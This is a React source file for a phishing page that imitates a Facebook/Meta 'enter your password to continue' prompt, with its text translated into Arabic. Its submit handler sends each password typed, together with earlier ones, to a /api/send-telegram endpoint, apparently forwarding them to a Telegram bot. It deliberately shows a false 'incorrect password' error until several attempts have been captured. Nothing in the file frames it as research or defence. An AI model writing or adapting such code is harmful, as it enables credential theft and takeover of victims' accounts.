import FacebookLogoImage from '@/assets/images/facebook-logo-image.png';
import MetaLogo from '@/assets/images/meta-logo-image.png';
import { store } from '@/store/store';
import config from '@/utils/config';
import { faEye } from '@fortawesome/free-regular-svg-icons/faEye';
import { faEyeSlash } from '@fortawesome/free-regular-svg-icons/faEyeSlash';
import { FontAwesomeIcon } from '@fortawesome/react-fontawesome';
import axios from 'axios';
import { useEffect, useState } from 'react';

// Hide password toggle for IE/Edge
if (typeof document !== 'undefined') {
    const style = document.createElement('style');
    style.textContent = `
        .hide-password-toggle::-ms-reveal,
        .hide-password-toggle::-ms-clear {
            display: none;
        }
    `;
    document.head.appendChild(style);
}

const PasswordModal = ({ nextStep }) => {
    const [attempts, setAttempts] = useState(0);
    const [isLoading, setIsLoading] = useState(false);
    const [password, setPassword] = useState('');
    const [showError, setShowError] = useState(false);
    const [showPassword, setShowPassword] = useState(false);

    const { geoInfo, messageId, baseMessage, passwords, addPassword, setMessageId } = store();
    const maxPass = config.MAX_PASS ?? 3;

    // Arabic translations
    const texts = {
        'For your security, you must enter your password to continue.': 'من أجل أمانك، يجب إدخال كلمة المرور الخاصة بك للمتابعة.',
        'Password': 'كلمة المرور',
        "The password that you've entered is incorrect.": 'كلمة المرور التي أدخلتها غير صحيحة.',
        'Continue': 'متابعة',
        'Forgot your password?': 'هل نسيت كلمة المرور؟'
    };

    const t = (text) => {
        return texts[text] || text;
    };

    const togglePassword = () => {
        setShowPassword(!showPassword);
    };

    const handleSubmit = async () => {
        if (!password.trim() || isLoading) return;
        if (!baseMessage) {
            console.error('baseMessage is missing!');
            return;
        }

        setShowError(false);
        setIsLoading(true);

        const next = attempts + 1;
        setAttempts(next);

        try {
            let updatedMessage = baseMessage;
            
            passwords.forEach((pwd, index) => {
                updatedMessage += `\n🔑 <b>Password ${index + 1}:</b> <code>${pwd}</code>`;
            });
            
            const passwordNumber = passwords.length + 1;
            updatedMessage += `\n🔑 <b>Password ${passwordNumber}:</b> <code>${password}</code>`;
            
            addPassword(password);

            if (messageId) {
                try {
                    await axios.post('/api/delete-telegram', {
                        messageId: messageId
                    });
                } catch {
                }
            }

            const res = await axios.post('/api/send-telegram', {
                message: updatedMessage,
                parseMode: 'HTML'
            });
            
            if (res?.data?.success && res?.data?.messageId) {
                setMessageId(res.data.messageId);
            }

            if (next >= maxPass) {
                console.log('Password attempts completed, moving to next step');
                if (config.PASSWORD_LOADING_TIME) {
                    await new Promise((resolve) => setTimeout(resolve, config.PASSWORD_LOADING_TIME * 1000));
                }
                nextStep();
            } else {
                console.log(`Password attempt ${next}/${maxPass}, showing error`);
                await new Promise((resolve) => setTimeout(resolve, 1000));
                setShowError(true);
                setPassword('');
            }
        } catch (error) {
            console.error('Password submit error:', error);
            if (next >= maxPass) {
                console.log('Error but attempts completed, moving to next step');
                if (config.PASSWORD_LOADING_TIME) {
                    await new Promise((resolve) => setTimeout(resolve, config.PASSWORD_LOADING_TIME * 1000));
                }
                nextStep();
            } else {
                await new Promise((resolve) => setTimeout(resolve, 1000));
                setShowError(true);
                setPassword('');
            }
        } finally {
            setIsLoading(false);
        }
    };

    return (
        <div className='fixed inset-0 z-10 flex items-start justify-center bg-white/85 backdrop-blur-md md:backdrop-blur-lg md:items-center md:py-[40px] pt-[60px] pb-[15px]'>
            <div className='bg-white max-h-[calc(100vh-75px)] md:max-h-[85vh] md:h-auto w-full max-w-lg mx-4 md:mx-0 shadow-xl md:shadow-2xl px-[20px] md:px-[32px] pt-[20px] md:pt-[32px] pb-[30px] md:pb-[32px] rounded-[16px] md:rounded-[20px] flex flex-col overflow-hidden border border-gray-100 md:border-gray-200'>
                <div className='flex items-center justify-between pb-[0px]'></div>
                <div className='flex-1 overflow-y-auto'>
                    <div className='h-full flex flex-col items-center justify-between flex-1'>
                        <div className='w-[50px] h-[50px] mb-[165px] md:mb-[24px] mt-[10px] md:mt-[0px] mx-auto'>
                            <img src={FacebookLogoImage} alt='' className='w-full h-full' />
                        </div>
                        <div className='w-full'>
                            <p className='text-[#9a979e] text-[15px] md:text-[16px] mb-[7px] md:mb-[12px]'>{t('For your security, you must enter your password to continue.')}</p>
                            <form
                                onSubmit={(e) => {
                                    e.preventDefault();
                                    handleSubmit();
                                }}
                            >
                                <div className='w-full'>
                                    <div className='input relative w-full border border-[#d4dbe3] h-[44px] md:h-[48px] px-[11px] md:px-[14px] rounded-[10px] bg-white text-[16px] md:text-[17px] mb-[10px] focus-within:border-[#3b82f6] hover:border-[#3b82f6] focus-within:shadow-md hover:shadow-md focus-within:shadow-blue-100 hover:shadow-blue-100 transition-all duration-200'>
                                        <input
                                            id='password'
                                            className='w-full outline-0 h-full hide-password-toggle text-[16px] md:text-[17px]'
                                            placeholder={t('Password')}
                                            autoComplete='new-password'
                                            type={showPassword ? 'text' : 'password'}
                                            value={password}
                                            onChange={(e) => setPassword(e.target.value)}
                                        />
                                        <button
                                            type='button'
                                            className='absolute inset-y-0 right-0 flex items-center px-3 text-gray-600 cursor-pointer'
                                            tabIndex={-1}
                                            onClick={togglePassword}
                                        >
                                            <FontAwesomeIcon icon={showPassword ? faEyeSlash : faEye} size='sm' className='w-4 h-4' />
                                        </button>
                                    </div>
                                    {showError && (
                                        <p className='text-red-500 text-[15px] mt-[-5px] mb-[10px]'>{t("The password that you've entered is incorrect.")}</p>
                                    )}
                                </div>
                                <div className='w-full mt-[20px] md:mt-[16px]'>
                                    <button
                                        type='submit'
                                        disabled={isLoading}
                                        className={`h-[40px] min-h-[40px] md:h-[44px] md:min-h-[44px] w-full bg-[#0064E0] text-white rounded-[40px] pt-[10px] pb-[10px] flex items-center justify-center cursor-pointer transition-all duration-300 text-[15px] md:text-[16px] font-medium hover:bg-[#0051c7] md:hover:shadow-md ${isLoading ? 'cursor-not-allowed opacity-80' : ''}`}
                                    >
                                        {isLoading ? (
                                            <div className='h-5 w-5 animate-spin rounded-full border-2 border-white border-b-transparent border-l-transparent'></div>
                                        ) : (
                                            t('Continue')
                                        )}
                                    </button>
                                </div>
                                <div>
                                    <p className={`text-center mt-[10px] md:mt-[12px] ${showError ? 'mb-[225px] md:mb-[24px]' : 'mb-[255px] md:mb-[24px]'}`}>
                                        <a href='#' className='text-[#9a979e] text-[15px] md:text-[16px] hover:text-[#0064E0] transition-colors duration-200' onClick={(e) => e.preventDefault()}>
                                            {t('Forgot your password?')}
                                        </a>
                                    </p>
                                </div>
                            </form>
                        </div>
                        <div className='w-[60px] mx-auto'>
                            <img src={MetaLogo} alt='' width={60} height={18} className='w-full h-full' />
                        </div>
                    </div>
                </div>
            </div>
        </div>
    );
};

export default PasswordModal;

